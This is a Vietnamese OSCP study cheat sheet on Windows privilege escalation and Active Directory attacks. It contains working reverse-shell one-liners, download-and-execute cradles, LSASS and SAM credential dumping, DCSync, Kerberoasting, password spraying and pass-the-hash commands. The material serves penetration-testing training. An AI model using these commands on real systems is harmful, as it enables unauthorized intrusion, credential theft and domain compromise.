# Windows & Active Directory Cheat Sheet – Chuẩn bị thi OSCP

> Thay `<IP>`, `<LHOST>`, `<LPORT>`, `<DC_IP>`, `<DOMAIN>`, `<NT>` (NT hash) bằng giá trị thực.
> Không lưu mật khẩu, hash hay token thật trong file này. Ghi chúng vào file notes riêng.
> Các lệnh Linux (Kali) để chuyển file, pivot, tạo listener nằm ở `Linux.md`.

## Mục lục

- [0. Quy trình leo quyền Windows (theo thứ tự)](#0-quy-trình-leo-quyền-windows-theo-thứ-tự)
- [1. Enumeration cơ bản](#1-enumeration-cơ-bản)
    - [1.1 Người dùng và quyền](#11-người-dùng-và-quyền)
    - [1.2 Hệ thống và patch](#12-hệ-thống-và-patch)
    - [1.3 Mạng](#13-mạng)
    - [1.4 Tiến trình và service](#14-tiến-trình-và-service)
    - [1.5 Thư mục và file khả nghi](#15-thư-mục-và-file-khả-nghi)
    - [1.6 PowerShell history (rất hay có mật khẩu)](#16-powershell-history-rất-hay-có-mật-khẩu)
    - [1.7 Credential và auto logon](#17-credential-và-auto-logon)
    - [1.8 Thiết lập bảo vệ (chỉ để biết)](#18-thiết-lập-bảo-vệ-chỉ-để-biết)
- [2. Tool tự động (chạy để đối chiếu)](#2-tool-tự-động-chạy-để-đối-chiếu)
- [3. Chuyển file (Windows)](#3-chuyển-file-windows)
    - [3.1 Tải về (victim)](#31-tải-về-victim)
    - [3.2 Gửi file lên Kali](#32-gửi-file-lên-kali)
    - [3.3 SMB (Kali chạy SMB server)](#33-smb-kali-chạy-smb-server)
    - [3.4 FTP từ dòng lệnh (không có GUI)](#34-ftp-từ-dòng-lệnh-không-có-gui)
    - [3.5 evil-winrm (đã có credential)](#35-evil-winrm-đã-có-credential)
    - [3.6 Netcat](#36-netcat)
- [4. Shell Windows](#4-shell-windows)
    - [4.1 Reverse shell một dòng (không mã hóa)](#41-reverse-shell-một-dòng-không-mã-hóa)
    - [4.2 Khi payload bị AV chặn](#42-khi-payload-bị-av-chặn)
- [5. Leo quyền cục bộ](#5-leo-quyền-cục-bộ)
    - [5.1 Token privilege: SeImpersonate / SeAssignPrimaryToken](#51-token-privilege-seimpersonate--seassignprimarytoken)
    - [5.2 Service cấu hình sai](#52-service-cấu-hình-sai)
    - [5.3 Scheduled task và script ghi được](#53-scheduled-task-và-script-ghi-được)
    - [5.4 AlwaysInstallElevated](#54-alwaysinstallelevated)
    - [5.5 DLL hijacking](#55-dll-hijacking)
- [6. Dump credential](#6-dump-credential)
    - [6.1 SAM, SYSTEM, SECURITY (cần admin)](#61-sam-system-security-cần-admin)
    - [6.2 LSASS (cần admin hoặc SeDebugPrivilege)](#62-lsass-cần-admin-hoặc-sedebugprivilege)
    - [6.3 Cached domain credentials (DCC2)](#63-cached-domain-credentials-dcc2)
    - [6.4 DPAPI, vault, KeePass](#64-dpapi-vault-keepass)
- [7. Pivoting trên Windows](#7-pivoting-trên-windows)
    - [7.1 netsh portproxy (khi đã có shell trên máy trung gian)](#71-netsh-portproxy-khi-đã-có-shell-trên-máy-trung-gian)
    - [7.2 Chisel và ligolo-ng](#72-chisel-và-ligolo-ng)
- [8. Enumeration AD](#8-enumeration-ad)
    - [8.1 PowerView](#81-powerview)
    - [8.2 nxc (NetExec, thay CrackMapExec)](#82-nxc-netexec-thay-crackmapexec)
    - [8.3 BloodHound](#83-bloodhound)
    - [8.4 Đồng bộ thời gian và DNS (lỗi Kerberos hay gặp)](#84-đồng-bộ-thời-gian-và-dns-lỗi-kerberos-hay-gặp)
- [9. Tấn công AD](#9-tấn-công-ad)
    - [9.1 Password spray](#91-password-spray)
    - [9.2 AS-REP Roasting (tài khoản bật "Do not require Kerberos preauthentication")](#92-as-rep-roasting-tài-khoản-bật-do-not-require-kerberos-preauthentication)
    - [9.3 Kerberoasting (tài khoản có SPN)](#93-kerberoasting-tài-khoản-có-spn)
    - [9.4 Lạm dụng ACL](#94-lạm-dụng-acl)
    - [9.5 Delegation](#95-delegation)
- [10. Lateral movement và thực thi từ xa](#10-lateral-movement-và-thực-thi-từ-xa)
    - [10.1 Pass-the-Hash (có NT hash)](#101-pass-the-hash-có-nt-hash)
    - [10.2 Pass-the-Ticket](#102-pass-the-ticket)
    - [10.3 Dùng password](#103-dùng-password)
    - [10.4 WinRM / PSRemoting (từ shell PowerShell)](#104-winrm--psremoting-từ-shell-powershell)
- [11. Domain privilege escalation và DCSync](#11-domain-privilege-escalation-và-dcsync)
    - [11.1 Dump NTDS qua DCSync (cần quyền replicate)](#111-dump-ntds-qua-dcsync-cần-quyền-replicate)
    - [11.2 NTDS.dit trên DC (nếu có admin trên DC)](#112-ntdsdit-trên-dc-nếu-có-admin-trên-dc)
    - [11.3 Golden / Silver Ticket (ghi nhớ khái niệm)](#113-golden--silver-ticket-ghi-nhớ-khái-niệm)
    - [11.4 Pass-the-Hash lên DC](#114-pass-the-hash-lên-dc)
- [12. Pattern hay gặp trong lab](#12-pattern-hay-gặp-trong-lab)
- [13. Checklist cho AD set](#13-checklist-cho-ad-set)
- [14. Lý thuyết cần nhớ nhanh](#14-lý-thuyết-cần-nhớ-nhanh)

---

## 0. Quy trình leo quyền Windows (theo thứ tự)

1. `whoami /all` và `whoami /priv`: xem đã có quyền gì. **Đây là bước đầu tiên luôn luôn làm.**
2. Thông tin hệ thống và phiên bản: để chọn exploit đúng.
3. Credential rơi rớt: `cmdkey`, registry, file config, PowerShell history, file `unattend.xml`.
4. Service và scheduled task bị cấu hình sai.
5. Token privilege (Potato).
6. Tool tự động (winPEAS, PowerUp, PrivescCheck) để đối chiếu, không thay thế việc tự kiểm tra.
7. Nếu có domain: chuyển sang phần AD (mục 9–11).

---

## 1. Enumeration cơ bản

### 1.1 Người dùng và quyền

```cmd
whoami
whoami /all
whoami /priv
net user
net user <username>
net localgroup administrators
net user /domain
net group "Domain Admins" /domain
```

### 1.2 Hệ thống và patch

```powershell
systeminfo
Get-HotFix
wmic qfe list brief      # máy cũ
hostname
```

### 1.3 Mạng

```cmd
ipconfig /all
arp -a
route print
netstat -ano
netstat -ano | findstr LISTENING
```

> Service chỉ nghe ở `127.0.0.1` là ứng viên tốt để tunnel bằng chisel/ligolo.

> Dò quét cả dải mạng bằng script `nmap_3step_scan.sh`: xem `Linux.md`, mục 4.1.

### 1.4 Tiến trình và service

```cmd
tasklist /v
tasklist /svc
sc query state= all
wmic service get name,displayname,pathname,startmode
schtasks /query /fo LIST /v
```

### 1.5 Thư mục và file khả nghi

```cmd
dir /a /s /b C:\*.txt C:\*.ini C:\*.xml C:\*.config C:\*.bak 2>nul
dir /s /b *pass* *cred* *vnc* *.kdbx 2>nul
```

```powershell
Get-ChildItem -Path C:\ -Include *pass*,*cred*,*.kdbx,*.config -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem C:\Users -Force -Recurse -ErrorAction SilentlyContinue | Select-Object FullName
```

**Ưu tiên kiểm tra:** `C:\inetpub\wwwroot`, `C:\xampp`, `C:\Users\*\Desktop`, `C:\Users\*\Documents`, `C:\Program Files`, `C:\Program Files (x86)`, `C:\Temp`, `C:\Backup`, `C:\Scripts`.

### 1.6 PowerShell history (rất hay có mật khẩu)

```cmd
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

```powershell
Get-Content (Get-PSReadlineOption).HistorySavePath
```

### 1.7 Credential và auto logon

```cmd
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
findstr /si password *.txt *.ini *.xml *.config *.cfg
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
dir /s /b unattend.xml sysprep.xml 2>nul
```

**Dùng credential đã có:**

```cmd
runas /savecred /user:<DOMAIN>\<user> "cmd /c whoami"
runas /user:<DOMAIN>\<user> cmd
```

### 1.8 Thiết lập bảo vệ (chỉ để biết)

```powershell
Get-MpComputerStatus
Get-ExecutionPolicy -List
```

---

## 2. Tool tự động (chạy để đối chiếu)

```cmd
winPEASx64.exe > winpeas.txt
```

```powershell
powershell -ep bypass
. .\PowerUp.ps1
Invoke-AllChecks | Out-File powerup.txt

Invoke-PrivescCheck     # PrivescCheck.ps1
.\Seatbelt.exe -group=all
.\SharpUp.exe audit
```

> Tool chỉ là gợi ý. Mọi finding phải kiểm tra bằng tay trước khi khai thác.

---

## 3. Chuyển file (Windows)

> Copy file từ máy Windows của bạn vào Kali khi không có cách nào khác: xem `Linux.md`, mục 7.1 (base64 qua Guacamole).

### 3.1 Tải về (victim)

```powershell
# PowerShell
Invoke-WebRequest -Uri "http://<LHOST>/nc.exe" -OutFile C:\Temp\nc.exe
(New-Object System.Net.WebClient).DownloadFile("http://<LHOST>/nc.exe", "C:\Temp\nc.exe")
Invoke-RestMethod -Uri "http://<LHOST>/file.zip" -OutFile C:\Temp\file.zip
Start-BitsTransfer -Source "http://<LHOST>/file.zip" -Destination C:\Temp\file.zip
IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/PowerUp.ps1')
```

```cmd
:: cmd
certutil -urlcache -split -f http://<LHOST>/nc.exe C:\Temp\nc.exe
:: Windows 10 / Server 2019 có sẵn curl.exe
curl.exe -o C:\Temp\wget.exe http://<LHOST>/wget.exe
bitsadmin /transfer job /download /priority normal http://<LHOST>/file.zip C:\Temp\file.zip
powershell.exe -c "IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/Invoke-PowerShellTcp.ps1')"
```

### 3.2 Gửi file lên Kali

```powershell
# HTTP (Kali chạy: python3 -m uploadserver 8000)
(New-Object System.Net.WebClient).UploadFile('http://<LHOST>:8000/upload', 'C:\Temp\loot.txt')
curl.exe -F 'files=@C:\Temp\loot.txt' http://<LHOST>:8000/upload
```

### 3.3 SMB (Kali chạy SMB server)

```bash
# Kali
impacket-smbserver share . -smb2support -user kali -password kali
```

```cmd
:: Victim
net use n: \\<LHOST>\share /user:kali kali
copy n:\file.exe C:\Temp\
copy C:\Temp\loot.txt n:\
net use n: /delete
```

### 3.4 FTP từ dòng lệnh (không có GUI)

```cmd
echo open <LHOST> > ftp.txt
echo USER anonymous >> ftp.txt
echo PASS anonymous >> ftp.txt
echo binary >> ftp.txt
echo GET nc.exe >> ftp.txt
echo bye >> ftp.txt
ftp -v -n -s:ftp.txt
```

### 3.5 evil-winrm (đã có credential)

```bash
evil-winrm -i <IP> -u <user> -p '<password>'
evil-winrm -i <IP> -u <user> -H <NT>

# Upload và download trong phiên evil-winrm
upload /path/local/file.exe C:\Temp\file.exe
download C:\Temp\loot.txt /path/local/loot.txt

# Chạy tool local không cần upload
evil-winrm -i <IP> -u <user> -p '<password>' -e /opt/Windows/exploits/executables -s /opt/Windows/exploits/Powershell
# Trong phiên: Invoke-Binary <tab> hoặc tên file .ps1
```

### 3.6 Netcat

```cmd
:: Nhận file trên victim
C:\Temp\nc.exe -nvlp 443 > C:\Temp\mimikatz.exe
:: Kali gửi file
nc <IP_VICTIM> 443 < mimikatz.exe
```

---

## 4. Shell Windows

```bash
# Kali: payload msfvenom (Metasploit chỉ 1 target)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o shell.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o shell.msi
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o met.exe
```

```bash
nc -lvnp <LPORT>
```

```cmd
C:\Temp\nc.exe -e cmd.exe <LHOST> <LPORT>
C:\Temp\nc64.exe -e cmd.exe <LHOST> <LPORT>
```

```powershell
# Invoke-PowerShellTcp (nishang), chạy từ Kali bằng http.server
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress <LHOST> -Port <LPORT>"
```

> Nếu shell hay bị chặn, thử đổi sang shell khác (nc, msfvenom) hoặc chạy qua evil-winrm nếu có credential.

### 4.1 Reverse shell một dòng (không mã hóa)

Trên Kali, mở listener:

```bash
rlwrap nc -lvnp <LPORT>
```

Trên victim, nếu có `nc.exe`:

```cmd
C:\Temp\nc.exe -e cmd.exe <LHOST> <LPORT>
```

PowerShell, kết nối trực tiếp (không tải file):

```powershell
powershell -nop -c "$c = New-Object System.Net.Sockets.TCPClient('<LHOST>',<LPORT>); $s = $c.GetStream(); [byte[]]$b = 0..65535|%{0}; while(($i = $s.Read($b,0,$b.Length)) -ne 0){ $d = (New-Object System.Text.ASCIIEncoding).GetString($b,0,$i); $o = (iex $d 2>&1 | Out-String); $r = $o + 'PS ' + (pwd).Path + '> '; $sb = ([text.encoding]::ASCII).GetBytes($r); $s.Write($sb,0,$sb.Length); $s.Flush() }; $c.Close()"
```

PowerShell tải `powercat.ps1` từ Kali rồi kết nối lại:

```bash
# Kali: thư mục chứa powercat.ps1
python3 -m http.server <HTTP_PORT>
```

```powershell
powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://<LHOST>:<HTTP_PORT>/powercat.ps1');powercat -c <LHOST> -p <LPORT> -e cmd"
```

Payload msfvenom ở dạng DLL (dùng cho DLL hijacking, mục 5.5):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o shell.dll
```

### 4.2 Khi payload bị AV chặn

Bước đầu tiên là xem AV nào đang chạy và nó chặn cái gì:

```powershell
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct
Get-MpComputerStatus
```

Kiểm tra xem bị chặn khi ghi file lên đĩa, khi tải về, hay khi chạy script trong bộ nhớ, rồi ghi lại vào note. Không dùng cheat sheet này để tắt AV, bypass AMSI hay obfuscate payload. Những kỹ thuật đó thuộc phần học riêng của OSEP. Chỉ thực hành chúng trong lab được cho phép và theo tài liệu khóa học.

---

## 5. Leo quyền cục bộ

### 5.1 Token privilege: SeImpersonate / SeAssignPrimaryToken

Chạy `whoami /priv`. Nếu thấy một trong hai quyền này đang **Enabled**, dùng Potato.

| Tool | Lệnh mẫu | Ghi chú |
|---|---|---|
| **PrintSpoofer** | `PrintSpoofer64.exe -i -c cmd` | Win 10 / Server 2016–2019 |
| **GodPotato** | `GodPotato-NET4.exe -cmd "cmd /c whoami"` | Rộng hơn, Win 8–11 / Server 2012–2022 |
| **JuicyPotatoNG** | `JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami > C:\Temp\out.txt"` | Dùng khi các tool khác không chạy |
| **RoguePotato / RogueWinRM** | `RogueWinRM.exe -p "C:\Temp\nc64.exe" -a "-e cmd.exe <LHOST> <LPORT>"` | Cần socat/redirect trên Kali nếu dùng |

```bash
# RogueWinRM: Kali cần chuyển cổng 135 về 9999
sudo socat tcp-listen:135,reuseaddr,fork tcp:<LHOST>:9999
```

Quyền khác đáng chú ý:

| Quyền | Cách khai thác |
|---|---|
| **SeBackupPrivilege** | `robocopy /b C:\Users\Administrator\Desktop C:\Temp` hoặc `reg save` SAM/SYSTEM (mục 6) |
| **SeRestorePrivilege** | Ghi đè file hệ thống. Cần tìm target cụ thể |
| **SeDebugPrivilege** | Dump LSASS (mục 6) |
| **SeTakeOwnershipPrivilege** | `takeown /f <file>` rồi `icacls` cấp quyền |

### 5.2 Service cấu hình sai

**Kiểm tra quyền trên service**

```cmd
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
accesschk.exe /accepteula -uwcqv user <tên_service>
accesschk.exe /accepteula -quvw "C:\Program Files\App\service.exe"
icacls "C:\Program Files\App\service.exe"
sc qc <tên_service>
```

**Đổi binPath thành lệnh khai thác** (có khoảng trắng sau dấu `=`)

```cmd
sc config <tên_service> binPath= "C:\Temp\shell.exe"
sc stop <tên_service>
sc start <tên_service>

:: Nếu đã có quyền sc config, có thể thêm user vào Administrators trực tiếp
sc config <tên_service> binPath= "cmd /c net localgroup Administrators <user> /add"
sc stop <tên_service> & sc start <tên_service>
:: Đăng xuất rồi đăng nhập lại để token được cập nhật
```

**Ghi đè file exe của service (nếu có quyền Write trên file)**

```cmd
copy C:\Temp\shell.exe "C:\Program Files\App\service.exe" /Y
sc stop <tên_service> & sc start <tên_service>
```

**Unquoted service path**

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```

Ví dụ: đường dẫn `C:\Program Files\My App\svc.exe` không có dấu nháy. Đặt file `C:\Program.exe` (hoặc `C:\Program Files\My.exe`) và khởi động lại service.

### 5.3 Scheduled task và script ghi được

```cmd
schtasks /query /fo LIST /v | findstr /i "TaskName Run User Status"
icacls "C:\path\to\task_script.exe"
```

- Nếu task chạy file không tồn tại và thư mục đó cho user **Modify/Write**, tạo file đó bằng payload và đợi task chạy.
- Nếu script ghi được, thêm dòng khai thác vào script.

```bash
# Kali: payload dùng để thay file thực thi của task
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o task.exe
```

### 5.4 AlwaysInstallElevated

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Nếu cả hai đều là `0x1`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o shell.msi
```

```cmd
msiexec /quiet /qn /i C:\Temp\shell.msi
```

### 5.5 DLL hijacking

- Dùng Process Monitor (procmon) lọc `NAME NOT FOUND` và `.dll`, tìm thư mục ghi được trong `PATH`.
- Đặt DLL độc hại vào thư mục đó với đúng tên, rồi chờ hoặc khởi động lại service/app.

---

## 6. Dump credential

### 6.1 SAM, SYSTEM, SECURITY (cần admin)

```cmd
reg save HKLM\SAM C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
reg save HKLM\SECURITY C:\Temp\SECURITY
```

```bash
# Kali: đọc offline
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
```

Nếu có **SeBackupPrivilege**: `robocopy /b` để copy các file đang bị khóa.

### 6.2 LSASS (cần admin hoặc SeDebugPrivilege)

```cmd
procdump64.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp
```

```cmd
:: Không có procdump: dùng comsvcs.dll (cần PID của lsass)
tasklist | findstr lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Temp\lsass.dmp full
```

```bash
# Kali: đọc file dump
pypykatz lsa minidump lsass.dmp
```

**Mimikatz (có thể bị Defender chặn, nên ưu tiên đọc file dump offline)**

```cmd
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
mimikatz.exe "privilege::debug" "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" exit
mimikatz.exe "privilege::debug" "lsadump::sam" exit
mimikatz.exe "privilege::debug" "lsadump::secrets" exit
mimikatz.exe "token::elevate" "lsadump::sam" exit
```

### 6.3 Cached domain credentials (DCC2)

```bash
impacket-secretsdump '<DOMAIN>/<user>:<password>@<IP>'
hashcat -m 2100 dcc2.txt /usr/share/wordlists/rockyou.txt
```

> `secretsdump` khi chạy đủ tham số sẽ cố dump SAM/LSA và cached credential, có thể làm nhiều bước ồn. Nếu chỉ cần NTDS, dùng `-just-dc` (mục 11.3).

### 6.4 DPAPI, vault, KeePass

```bash
donpapi collect -t <IP> -u <user> -p '<password>' -d <DOMAIN>
keepass2john Database.kdbx > kdbx.hash
hashcat -m 13400 kdbx.hash rockyou.txt      # KeePass 2.x; kiểm tra mode trước khi dùng
```

---

## 7. Pivoting trên Windows

### 7.1 netsh portproxy (khi đã có shell trên máy trung gian)

```cmd
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<IP_NỘI_BỘ>
netsh advfirewall firewall add rule name="fwd8080" protocol=TCP dir=in localport=8080 action=allow
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

### 7.2 Chisel và ligolo-ng

Xem chi tiết ở `Linux.md`, mục 11.2 và 11.3. Phía Windows chỉ cần đổi binary: `chisel.exe client <LHOST>:8000 R:socks` hoặc `agent.exe -connect <LHOST>:11601 -ignore-cert`.

---

## 8. Enumeration AD

### 8.1 PowerView

```powershell
Import-Module .\PowerView.ps1
Get-NetDomain
Get-DomainController
Get-NetUser | Select-Object samaccountname,description
Get-DomainGroupMember -Identity "Domain Admins"
Get-NetComputer | Select-Object name,operatingsystem
Find-LocalAdminAccess
Find-DomainShare -CheckShareAccess
Get-DomainUser -PreauthNotRequired          # ứng viên AS-REP
Get-DomainUser -SPN                         # ứng viên Kerberoast
Get-DomainComputer -Unconstrained           # delegation không giới hạn
Get-DomainObjectAcl -Identity <user> -ResolveGUIDs
```

### 8.2 nxc (NetExec, thay CrackMapExec)

```bash
nxc smb <DC_IP> -u <user> -p '<pass>' --users --groups --pass-pol
nxc smb <DC_IP> -u <user> -p '<pass>' --shares
nxc smb <IP_RANGE> -u <user> -p '<pass>' --loggedon-users
nxc smb <IP_RANGE> -u <user> -p '<pass>'          # kiểm tra có admin ở máy nào (Pwn3d!)
nxc ldap <DC_IP> -u <user> -p '<pass>' --kerberoasting tgs.txt --asreproast asrep.txt
nxc winrm <IP> -u <user> -p '<pass>'
nxc smb <IP> -u <user> -p '<pass>' -x "whoami /all"
nxc smb <IP> -u <user> -p '<pass>' --sam
nxc smb <IP> -u <user> -p '<pass>' --lsa
```

Dùng `smbclient` xem share khi cần duyệt chi tiết:

```bash
smbclient //<IP>/<share> -U '<DOMAIN>/<user>%<pass>'
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
```

### 8.3 BloodHound

```bash
# Thu thập từ Kali
bloodhound-python -u <user> -p '<pass>' -d <DOMAIN> -ns <DC_IP> -c All --zip
```

```powershell
# Thu thập từ victim
.\SharpHound.exe -c All --zipfilename bh.zip
```

Trong BloodHound: **Mark as owned** user đã có, sau đó chạy **Shortest Path to Domain Admins**. Kiểm tra thêm các cạnh `ForceChangePassword`, `GenericAll`, `GenericWrite`, `WriteDacl`, `AllowedToDelegate`.

> Nếu không có BloodHound, dùng PowerView để tìm đường đi bằng tay (mục 8.1).

### 8.4 Đồng bộ thời gian và DNS (lỗi Kerberos hay gặp)

```bash
# Lỗi KRB_AP_ERR_SKEW: đồng bộ giờ với DC
sudo ntpdate <DC_IP>
sudo rdate -n <DC_IP>

# Dùng FQDN thay vì IP cho Kerberos
echo "<DC_IP> dc01.<domain> <domain>" | sudo tee -a /etc/hosts
```

---

## 9. Tấn công AD

### 9.1 Password spray

```bash
nxc smb <DC_IP> -u users.txt -p '<password>' --continue-on-success
nxc winrm <IP> -u users.txt -p '<password>' --continue-on-success
nxc rdp <IP> -u users.txt -p '<password>' --continue-on-success
```

> Luôn kiểm tra `--pass-pol` trước. Chỉ spray một mật khẩu mỗi lần và chờ đủ thời gian reset lockout.

### 9.2 AS-REP Roasting (tài khoản bật "Do not require Kerberos preauthentication")

```bash
impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -dc-ip <DC_IP> -format hashcat -outputfile asrep.txt -no-pass
impacket-GetNPUsers <DOMAIN>/<user>:<pass> -dc-ip <DC_IP> -request
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

```cmd
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
```

### 9.3 Kerberoasting (tài khoản có SPN)

```bash
impacket-GetUserSPNs <DOMAIN>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile tgs.txt
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

```cmd
Rubeus.exe kerberoast /outfile:hashes.txt
```

### 9.4 Lạm dụng ACL

| Quyền trên object | Lệnh mẫu (PowerView) |
|---|---|
| **ForceChangePassword** / **GenericAll** trên user | `net user <target> NewPass123! /domain` (hoặc `Set-DomainUserPassword`) |
| **GenericAll** / **GenericWrite** trên group | `Add-DomainGroupMember -Identity "Domain Admins" -Members <user>` |
| **WriteDacl** trên domain | `Add-DomainObjectAcl -TargetIdentity <DOMAIN> -PrincipalIdentity <user> -Rights DCSync` |
| **GenericWrite** trên user | Gán SPN rồi Kerberoast (`Set-DomainObject -Identity <target> -Set @{serviceprincipalname='x/y'}`) |

### 9.5 Delegation

```bash
# Constrained delegation
impacket-findDelegation <DOMAIN>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <SPN> -impersonate Administrator <DOMAIN>/<svc_user>:<pass> -dc-ip <DC_IP>
export KRB5CCNAME=Administrator@<SPN>.ccache
impacket-psexec -k -no-pass <DOMAIN>/Administrator@<host>.<domain>
```

- **Unconstrained**: máy có cờ TRUSTED_FOR_DELEGATION là mục tiêu cần lấy TGT của máy hoặc user kết nối tới.
- **RBCD**: kiểm tra trong BloodHound (`AllowedToAct`).

---

## 10. Lateral movement và thực thi từ xa

### 10.1 Pass-the-Hash (có NT hash)

```bash
impacket-psexec <DOMAIN>/<user>@<IP> -hashes :<NT>
impacket-wmiexec <DOMAIN>/<user>@<IP> -hashes :<NT>
impacket-smbexec <DOMAIN>/<user>@<IP> -hashes :<NT>
evil-winrm -i <IP> -u <user> -H <NT>
nxc smb <IP> -u <user> -H <NT> -x "whoami"
xfreerdp /v:<IP> /u:<user> /pth:<NT> /cert:ignore   # cần Restricted Admin mode bật
```

### 10.2 Pass-the-Ticket

```cmd
:: Windows (Rubeus)
Rubeus.exe asktgt /user:<user> /rc4:<NT> /ptt
Rubeus.exe dump /service:krbtgt /nowrap
Rubeus.exe ptt /ticket:<base64>
klist
```

```bash
# Linux
impacket-getTGT <DOMAIN>/<user> -hashes :<NT>
export KRB5CCNAME=<user>.ccache
impacket-psexec -k -no-pass <DOMAIN>/<user>@<host>.<domain>
```

### 10.3 Dùng password

```bash
impacket-psexec <DOMAIN>/<user>:'<pass>'@<IP>
evil-winrm -i <IP> -u <user> -p '<pass>'
xfreerdp /v:<IP> /d:<DOMAIN> /u:<user> /p:'<pass>' /cert:ignore /dynamic-resolution +clipboard
```

**RDP bị chặn vì "Workstations allowed"**: kiểm tra bằng `net user <user> /domain`. Nếu có danh sách máy được phép, đặt tên máy client trùng với một tên trong danh sách:

```bash
sudo hostnamectl set-hostname <TÊN_ĐƯỢC_PHÉP>
xfreerdp /v:<IP> /u:<user> /p:'<pass>' /client-hostname:<TÊN_ĐƯỢC_PHÉP> /cert:ignore
```

### 10.4 WinRM / PSRemoting (từ shell PowerShell)

```powershell
$cred = Get-Credential
Enter-PSSession -ComputerName <IP> -Credential $cred
Invoke-Command -ComputerName <IP> -Credential $cred -ScriptBlock { whoami }
```

---

## 11. Domain privilege escalation và DCSync

### 11.1 Dump NTDS qua DCSync (cần quyền replicate)

```bash
impacket-secretsdump '<DOMAIN>/<user>:<pass>@<DC_IP>' -just-dc
impacket-secretsdump '<DOMAIN>/<user>:<pass>@<DC_IP>' -just-dc-user Administrator
impacket-secretsdump -hashes :<NT> '<DOMAIN>/Administrator@<DC_IP>' -just-dc-ntlm
```

> `-just-dc` chỉ dùng giao thức DRSUAPI, không upload file hay tạo service. Không có cờ này, secretsdump sẽ thử thêm các bước ồn hơn.

```cmd
mimikatz "privilege::debug" "lsadump::dcsync /domain:<DOMAIN> /user:Administrator" exit
mimikatz "lsadump::dcsync /domain:<DOMAIN> /user:krbtgt" exit
```

### 11.2 NTDS.dit trên DC (nếu có admin trên DC)

```cmd
ntdsutil "activate instance ntds" "ifm" "create full C:\Temp\ntds" q q
```

### 11.3 Golden / Silver Ticket (ghi nhớ khái niệm)

| Loại | Cần hash | Cấp gì |
|---|---|---|
| **Golden Ticket** | hash của `krbtgt` | TGT giả, dùng được trên toàn domain |
| **Silver Ticket** | hash của tài khoản service | TGS giả cho một service cụ thể |

### 11.4 Pass-the-Hash lên DC

```bash
impacket-psexec <DOMAIN>/Administrator@<DC_IP> -hashes :<NT>
evil-winrm -i <DC_IP> -u Administrator -H <NT>
```

---

## 12. Pattern hay gặp trong lab

| Dấu hiệu | Kỹ thuật | Bước tiếp theo |
|---|---|---|
| `whoami /priv` có SeImpersonate Enabled | Potato (mục 5.1) | PrintSpoofer hoặc GodPotato |
| User có quyền `SERVICE_CHANGE_CONFIG` trên service chạy SYSTEM | Đổi binPath (mục 5.2) | Thêm user vào Administrators hoặc chạy reverse shell |
| Thư mục chứa file thực thi của task có quyền Modify cho user | Thay file (mục 5.3) | Đợi task chạy |
| Service path có khoảng trắng và không có dấu nháy | Unquoted service path (mục 5.2) | Đặt file đúng vị trí |
| `sudo -l` / `whoami /priv` cho thấy quyền đặc biệt | Đọc kỹ đầu ra, tra từng quyền | — |
| Có credential trong file config, DefaultPassword, unattend.xml | Credential reuse | Spray trên các máy khác |
| `cmdkey /list` có entry | `runas /savecred` | Chạy lệnh như user đó |
| Share có file backup, log, script | Đọc file, tìm credential | Dùng credential vừa tìm |
| RDP bị chặn bởi "Workstations allowed" | Đặt `/client-hostname` | Đăng nhập RDP |
| Có hash của admin trên máy khác | Pass-the-Hash | psexec, evil-winrm hoặc RDP với `/pth` |
| User có SPN | Kerberoast | GetUserSPNs + hashcat `-m 13100` |
| Tài khoản bật pre-auth tắt | AS-REP Roast | GetNPUsers + hashcat `-m 18200` |
| User có DS-Replication rights | DCSync | `secretsdump -just-dc` |
| Có file `.kdbx` trong share | KeePass | `keepass2john` rồi crack |
| Git repo lộ secret | Tìm secret trong lịch sử | `git log -p`, `git show <commit>` |
